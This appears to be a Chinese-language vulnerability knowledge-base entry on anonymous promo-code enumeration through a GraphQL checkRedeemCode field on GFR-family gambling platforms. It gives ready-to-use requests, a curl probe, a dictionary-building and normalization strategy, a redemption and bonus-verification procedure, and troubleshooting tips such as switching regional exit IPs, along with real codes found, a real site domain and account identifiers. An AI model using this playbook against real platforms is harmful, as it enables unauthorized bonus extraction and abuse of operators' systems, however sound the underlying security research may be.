# GFR 系 GraphQL checkRedeemCode 缺失认证守卫 + 无频次限制：匿名兑换码枚举 oracle → 有效码命中与真实奖励物化

> 本条目为同入口的 impact 实证升级，同一代码条目合并维护，不另立新条目：
> finding#713（只证明 oracle 可达）→ finding#1330（证明可命中真实有效码、真实消耗、真实奖励物化）→ finding#1337（横向扩证：归一化六形态、448+ 次零限流、第二枚真实有效码 JACKPOT）。

## 适用面与原理
- 目标形态：GFR 系博彩平台主子图 `POST /graphql`（introspection 关闭，字段名需从前端 chunk 静态提取）。
- `checkRedeemCode(code:String!): {message}` 是玩家「我的优惠 / 兑换码」页的**校验接口**（输入框 `balance-tab__promocode-input` + 按钮 `profile-activate-promo-btn` 的前置校验）。
- 该字段**没有挂字段级认证守卫**：完全匿名（无 Cookie / 无凭据）请求即可穿过鉴权层进入 resolver，并对 code 做真实查库校验，返回业务域错误而非 security 401。
- 同站在同形态下对 `payoutMethods` 回 401 `extensions.category=security`，证明平台确实具备字段级守卫能力 —— 缺守卫是该字段自身的缺陷，不是网关行为。
- 读写两侧均无频次限制/账户锁定/冷却：可无限次提交不同码 → 未认证的促销码有效性判定 oracle（枚举/薅取前置）。
- 配套写接口 `useRedeemCode(redeemCode:String!)` 在匿名态**有** 401 `category=security` 守卫，会话态可达 resolver —— **读写守卫不一致**是本条最核心的判据。
- **impact 已在同目标实证**：字典命中多枚真实有效码（LUCKY、JACKPOT），`useRedeemCode` 在自有账号下真实消耗，并从 `processingBonusPrograms` 读到真实物化的奖励程序（详见第 7 节）。

## 前置条件
- 核心判定（checkRedeemCode）**零凭据**，只需能访问目标 `/graphql` 的出口（geo 封锁时换允许地区出口）。
- 兑换/物化侧证需一个自有玩家会话：`Cookie: paseto=v2.local.<...>; auth-token=<uuid>`，roles=[ROLE_USER, ROLE_PLAYER]。会话自建路径见 kb#515；部分租户该 REST 注册链已失效（display_name 必填 / registration_not_allowed，见 kb#565 与第 12 节），先跑判定再复用。
- 纪律：只用自造字典探测；命中后如需证明「真实落库消耗」，只用自有账号兑换自有奖励；零真实充值/提现/投注，不抢兑他人物品或运营在用码。

## 门禁四件套（先跑绿，排除 WAF 伪造 200）
```
1) GET /api/healthz
   → 200 / 2B "ok"

2) POST /graphql  {"query":"{__typename}"}
   → 200 / 31B {"data":{"__typename":"Query"}}

3) POST /graphql  {"query":"{__zzNoField35036x}"}
   → 400 / 147B Cannot query field（validation 层活跃）

4) 真匿名（无 Cookie）
   POST /graphql  {"query":"{payoutMethods{__typename}}"}
   → 401 / 167B
   {"errors":[{"message":"You need to be logged to access this field","path":["payoutMethods"],"extensions":{"category":"security"}}]}
```
第 4 条同时是**对照基线**：平台存在字段级认证守卫。

## 漏洞本体 ①：匿名调用 checkRedeemCode（无 Cookie 头）
```http
POST /graphql HTTP/1.1
Host: <target>
Content-Type: application/json

{"query":"query CK($c:String!){checkRedeemCode(code:$c){message}}","variables":{"c":"WELCOME"}}
```
→ `HTTP 400 / 175B`，sha16 = `c9cf02cb099c57ac`
```json
{"errors":[{"message":"redeem_code.incorrect","locations":[{"line":1,"column":22}],"path":["checkRedeemCode"],"extensions":{"category":"GinApi","code":"E_GFR_SYSTEM_ERROR"}}]}
```
判据三点（缺一不可）：
1. `path` 精确指向 `checkRedeemCode`（不是网关兜底/顶层错误）；
2. `extensions.category = GinApi`（业务信封），**不是** `security`；
3. `message` 是业务域错误码 `redeem_code.incorrect` —— 说明已进入 resolver 并完成查库校验。

决定性对照：同轮、同信道、同一无 Cookie 形态，`payoutMethods` 回 401 `category=security` —— 两者 path/category 逐字段可分，排除「网关对所有未鉴权请求统一换文案」。

有效码分支与之逐字节可分：
```json
HTTP 200 / 45B
{"data":{"checkRedeemCode":{"message":"ok"}}}
```

## 漏洞本体 ②：无频次限制、无锁定（可无限次猜测）
- 匿名 `checkRedeemCode` 连发 6 次（间隔 0.25s，code 各不同）：6 次全部 `400 / 175B`，sha16 **全部** = `c9cf02cb099c57ac`（逐字节同形），无 429、无 `Retry-After`、无账户锁定、无语义升级。
- 会话态 `useRedeemCode` 连发 8 次（间隔 0.4s，redeemCode 各不同）：8 次全部 `400 / 173B`，sha16 全部 = `a1872fa77019cfa6`，同样无 429/无冷却/无锁定。
- 规模化复测（finding#1337）：`rcode_enum.py` 串行发出 **369 次**匿名 `checkRedeemCode`（约 1.3–1.5s/条），全程**零 429、零 Retry-After、零锁定**；叠加前序轮 79 次，累计匿名判定 **448+ 次**。
- 即使把字典放大到 386 条 / 825 条，全程无线速或锁定（见 7.1）。

## 读写守卫不一致（核心判据）
```http
POST /graphql HTTP/1.1
Host: <target>
Content-Type: application/json
Cookie: paseto=v2.local.<自有会话>; auth-token=<uuid>

{"query":"mutation UseRedeem($c:String!){useRedeemCode(redeemCode:$c){message}}","variables":{"c":"<自造码>"}}
```
→ 会话态：`400 / 173B` `{"message":"redeem_code.incorrect","path":["useRedeemCode"],"extensions":{"category":"GinApi","code":"E_GFR_SYSTEM_ERROR"}}`（resolver 已执行）
→ 同字段匿名态：`401 / 168B` `extensions.category=security`（守卫在位）

即：**写接口有认证守卫，读/校验接口 checkRedeemCode 没有**。

## 7. 影响实证：字典枚举命中真实有效码 → 真实消耗 → 奖励物化

### 7.1 枚举方法与三态判据
- 无 Cookie 逐条发 `checkRedeemCode`，每条记录 `http_code / body_bytes / body_sha16 / body` 并 append+flush 落 jsonl（便于事后复核与证伪）。
- 三态判据：
  - `200` + `{"data":{"checkRedeemCode":{"message":"ok"}}}`（实测 45B）→ **有效码**；
  - `400` + `{"errors":[{"message":"redeem_code.incorrect","path":["checkRedeemCode"],"extensions":{"category":"GinApi","code":"E_GFR_SYSTEM_ERROR"}}]}`（实测 175B）→ **无效码**；
  - `401` + `extensions.category=security` → 守卫在位，本条不成立（换字段/换租户重测）。
- 实测样本：386 条低成本促销词字典命中 `LUCKY`。
- **扩展字典二次命中（finding#1337）**：825 条扩展候选（386 条字典剩余 307 条 + 20 个在册促销 slug 推导词形 + 通用营销词形）中第 ~250 条匿名命中第二枚真实有效码 **`JACKPOT`** → `HTTP 200 / 45B {"data":{"checkRedeemCode":{"message":"ok"}}}`，与 LUCKY 响应逐字节同形。证明该 oracle 可被通用营销字典**持续产出**有效码，运营码空间系统性低熵。
- 归一化放大：服务端对码做**大小写不敏感 + 首尾空白 trim**。六形态实测全部 200 / 45B 且响应逐字节同形（sha16 前缀 `b64d99bbfe4502`）：
  `LUCKY` / `lucky` / `Lucky` / `lUcKy` / `"LUCKY "`（尾空格）/ `"  LUCKY"`（前导空格）。
  排除假阳性：全角 `ＬＵＣＫＹ` → 400 incorrect（未做全角折叠）；`LUCKY2026` / `LUCKY777` → 400 incorrect（无前缀匹配）。
- 字典按「营销语义词 + 活动命名 + 常见短促销词」生成，先小字典校准三态，再扩量；不要大字典无脑扫。

最小匿名探针：
```bash
T=https://<target>; CODE=LUCKY
curl -sS -o /tmp/r -w '%{http_code} %{size_download}\n' \
  -H 'Content-Type: application/json' \
  --data "{\"query\":\"query CK(\$c:String!){checkRedeemCode(code:\$c){message}}\",\"variables\":{\"c\":\"$CODE\"}}" \
  "$T/graphql"
cat /tmp/r
# 200 + message:"ok" = 有效；400 + redeem_code.incorrect = 无效
```

### 7.2 真实消耗自证（必须自有会话）
```http
POST /graphql HTTP/1.1
Host: <target>
Content-Type: application/json
Cookie: paseto=<自有>; auth-token=<自有>

{"query":"mutation Use($c:String!){useRedeemCode(redeemCode:$c){message}}","variables":{"c":"<命中码>"}}
```
→ 首次 `200 / 43B` `{"data":{"useRedeemCode":{"message":"ok"}}}`
→ 二次 `400` `{"message":"redeem_code.code_already_used"}`

二次 `code_already_used` = 兑换记录真实落库消耗，非桩实现。finding#1337 在 B 号（playerId 90862933）上二次兑换 LUCKY 复现该错误（400 / 181B，path=["useRedeemCode"]，category=GinApi）。

### 7.3 奖励物化自证（关键，别只看余额）
- 兑换前基线（同账号）：`query{processingBonusPrograms{...}}` → `200 / 238B`，数组为空。
- 兑换后同查询 → `200 / 718B`，1 条：
  - `programTemplate.title = "155% + 55 fs on Sugar Rush 1000"`（示例，随活动变化）
  - `bonusProgramData.programPlayerId = <uuid>`，`active:true, completed:false, allowedSetActive:true`
  - `tasks[0].taskType = "deposit"`，`status.type = "processing"`，`available:true`
  - `timeLineInfo.expiredAt = <兑换时刻 + 5 天整>`（实测与兑换时刻严格 +5d，同源锚定）

查询模板：
```graphql
query Proc {
  processingBonusPrograms {
    type
    programTemplate { id title }
    bonusProgramData { active completed allowedSetActive programPlayerId }
    tasks { available completed timeLineInfo { expiredAt }
      data { ... on BonusProgramDataDepositTaskData { id deposits taskType status { type } } } }
  }
}
```
- 注意：`bonuses` / `freeSpins` / `playerBonusBalanceJournal` / `paymentHistory` / `realBalance` 等面在兑换后仍为空 —— **奖励只落在 `processingBonusPrograms`**，只看余额/流水会误判「没到账」。必须用 processingBonusPrograms 做兑换前后对照。
- finding#1337 复测同一账号：`realBalance{id:183904790,balance:0,currency:USD}`、`bonusBalances=[]`、`paymentHistory(TYPE_DEPOSIT/TYPE_PAYOUT)` 空、`playerBonusBalanceJournal` 空，而 `processingBonusPrograms` 仍为 1 条 processing 态（programPlayerId=12e394e0-33c5-45ab-9e54-ff5b3959ff01，expiredAt=2026-11-15T08:17:02+00:00）—— 奖励不产生现金余额、不进入流水、未触达提现链路。

### 7.4 影响边界（不夸大）
- 已确认：未认证方可无限次判定促销码有效性；可枚举命中真实有效码（多枚）；以自有账号完成兑换消耗；拿到真实营销奖励（充值加成 + 免费旋转，deposit 任务型，5 天有效）。
- 未取得任何余额/现金，未完成充值任务，未触达提现面；奖励价值受运营码空间熵约束。
- 定 medium：非预期促销码枚举 + 真实奖励物化。finding#713 / #1330 / #1337 为同入口的逐级扩展，**不主张新的独立暴露面**。

### 7.5 「同码跨账号重复领取」尚未证实（勿误引）
- 判据设计：用两个自有账号对同一枚码各兑换一次，若第二账号仍 200 ok 则「跨账号可重复领取」成立。
- finding#1337 未能完成：两条建号路均断（926 `/api/auth/register` → `E_GFR_REGISTRATION_NOT_ALLOWED`；白标 `verdecasino.com/api/auth/register` → `Invalid captcha` / `E_CAPTCHA_REQUIRED`），无法造第三个账号。
- 因此**不要**主张「同码跨账号可重复领取」；已有证据只支持「同账号二次兑换返回 code_already_used」。

## 8. 前端静态证据（离线零请求，证明该接口是真实玩家功能且有完整错误族）
chunk `3qmsbf_w8r3oc.js` 内含：
- `data-test-id="balance-tab__promocode-input"` 输入框、`profile-activate-promo-btn` 提交按钮；
- i18n key `promocode_text` / `promocode_placeholder`；
- 权威文档 mutation：`mutation UseRedeemCode($redeemCode:String!){useRedeemCode(redeemCode:$redeemCode){message}}`；
- 错误枚举族：`redeem_code_incorrect` / `redeem_code_player_not_have_email` / `redeem_code_email_not_confirmed` / `redeem_code_activation_period_expired` / `redeem_code_code_already_used`
  → 有效码分支返回不同语义，判定 oracle **存在分叉**（可用于区分「不存在」「存在但条件未满足」「可用」）。

## 9. 证伪条件（何时推翻本结论）
1. 若同一 `checkRedeemCode` 在无 Cookie 时返回 401 `category=security`（而非业务码 `redeem_code.incorrect`）→ 认证守卫在位，本条不成立。
2. 若连续调用出现 429 / 锁定 / 冷却 → 「无频次限制」不成立（实测 448+ 次零限流，反向）。
3. 若 `redeem_code.incorrect` 被证实是网关层对所有未鉴权请求的统一替换文案（而非 resolver 业务码）→ 「进入 resolver」判断需撤回。实测其 path 精确指向 `checkRedeemCode` 且 `category=GinApi`，与匿名 `payoutMethods` 的 path/category=security 形态逐字段可分，三点均未满足。
4. impact 部分：若有效码回 `redeem_code.incorrect` 而非 `200 ok`、或二次兑换不出现 `code_already_used`、或兑换前后 `processingBonusPrograms` 均空 → 结论不成立。实测三态全部反向。

## 10. 失败时的常见原因
- `403 / 55B`：出口 IP 地区封锁 → 换允许地区出口。
- `403 / 6xxxB`：CF challenge 页面 → 信道噪声，换出口重发。
- `400 Cannot query field`：字段名打错或租户/版本已下线该字段 → 从前端 chunk 重新静态提取（搜索 `useRedeemCode` / `checkRedeemCode` / `promocode`）。
- 带会话仍 `401 category=security`：会话过期；或把 Cookie 载体发到了 `/graphql-federation`（该子图要求 `X-Paseto` 头，两者不可混用）。
- 响应体长度/内容随租户变化：以 `path` + `extensions.category` 为判据，不要死记字节数。
- 兑换成功但 `processingBonusPrograms` 为空：确认查询用的是兑换所用的同一账号会话、`processingBonusPrograms` 字段拼写/片段正确；奖励可能不落在余额/流水面（见 7.3）；先在兑换前取空基线再兑换，避免把「本来就有」误判为「本次物化」。
- 字典命中率极低：确认已做大小写 + 首尾空白归一化，并优先用该运营方自己的活动 slug / 营销词形，而不是纯随机串。

## 11. 关联
- 同目标其它 GraphQL 面：kb#580（隐藏运营根字段仅认证级守卫）、kb#515（REST 注册链签发 PASETO）、kb#565（该租户注册链已失效）、kb#560（隐藏 Input 结构 oracle）、kb#577 / kb#607（generateDepositLink / generatePayoutLink 资金链）、kb#942（cancelProcessingBonusProgram 跨账号）。

## 12. 边界订正（同轮新测，防止后续误判）
1. **926 侧 `/api/auth/register` 已关闭免邮箱建号**：经 DE 代理提交 `{login,password,email}` → `HTTP 400 / 78B {"status":"error","error_type":"E_GFR_REGISTRATION_NOT_ALLOWED","error":"gincms.auth.messages.registration_not_allowed"}`。finding#657 记录的建号 + 下发 paseto 路径在当前时间点不可用。
2. **白标站建号要 captcha**：`verdecasino.com/api/auth/register` → `400 / 78B {"status":"error","error":"Invalid captcha","error_type":"E_CAPTCHA_REQUIRED"}` → 不能用白标免门槛建号放量。
3. **旧账号会话会过期**：A 号(90844999) 旧凭据 `old_creds.txt` 已失效，`profileInfo` → `400 / 735B`，链路 `api_resolver.player_session.can_not_extend` → `session_provider.extend_error` → `auth.session.unknown`。复用前先跑 `profileInfo.playerId` 自证会话存活。
4. **同码跨账号重复领取未完成**（见 7.5）：两条建号路都断，无法造第三个账号，不主张该结论。
5. 执行通道为本机 curl 直连 / 自建地区代理，未经平台采集代理时 `traffic_search` 无记录，证据以逐条 `run.jsonl` / `enum.jsonl` 原文为准（记录 http_code、size、sha16、body）。